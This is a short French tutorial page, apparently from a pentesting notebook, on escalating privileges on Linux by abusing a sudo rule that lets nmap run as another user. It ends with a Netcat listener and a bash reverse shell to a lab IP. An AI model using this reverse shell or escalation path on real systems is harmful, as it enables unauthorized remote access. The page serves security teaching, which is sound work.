---
icon: terminal
---

# Sudo (Nmap) - Élévation de privilèges Linux

Avec la commande suivante, nous vérifions si notre utilisateur **a des privilèges** Sudoers :

```bash
sudo -l
```

<div data-full-width="true"><figure><img src="../../.gitbook/assets/Pasted image 20231119224951.png" alt=""><figcaption></figcaption></figure></div>

Si vous exécutez avec **sudo -u jordan nmap** et qu'il est accepté, cela signifie qu'aucun mot de passe ne vous sera demandé, et la commande est exécutée en tant qu'utilisateur jordan :

<figure><img src="../../.gitbook/assets/Pasted image 20231119225125.png" alt=""><figcaption></figcaption></figure>

Recherchez sur la page [gtfonbins](https://gtfobins.github.io/) en filtrant par **Nmap** :

<figure><img src="../../.gitbook/assets/Pasted image 20231119225156.png" alt=""><figcaption></figcaption></figure>

Enfin, si nous exécutons la commande suivante, nous obtiendrons un shell comme Jordan

<figure><img src="../../.gitbook/assets/Pasted image 20231119225402.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/Pasted image 20231119225916.png" alt=""><figcaption></figcaption></figure>

Tout comme avec nmap, lorsque vous écrivez, cela ne s'affiche pas. Ce que nous ferons, c'est nous mettre en écoute avec Netcat depuis notre terminal :

```bash
nc -nlvp 443
```

Et dans la console de nmap, exécutez la commande suivante pour obtenir un shell inversé :

```bash
bash -c "bash -i >& /dev/tcp/192.168.71.128/443 0>&1"
```

<figure><img src="../../.gitbook/assets/Pasted image 20231119230952.png" alt="" width="563"><figcaption></figcaption></figure>
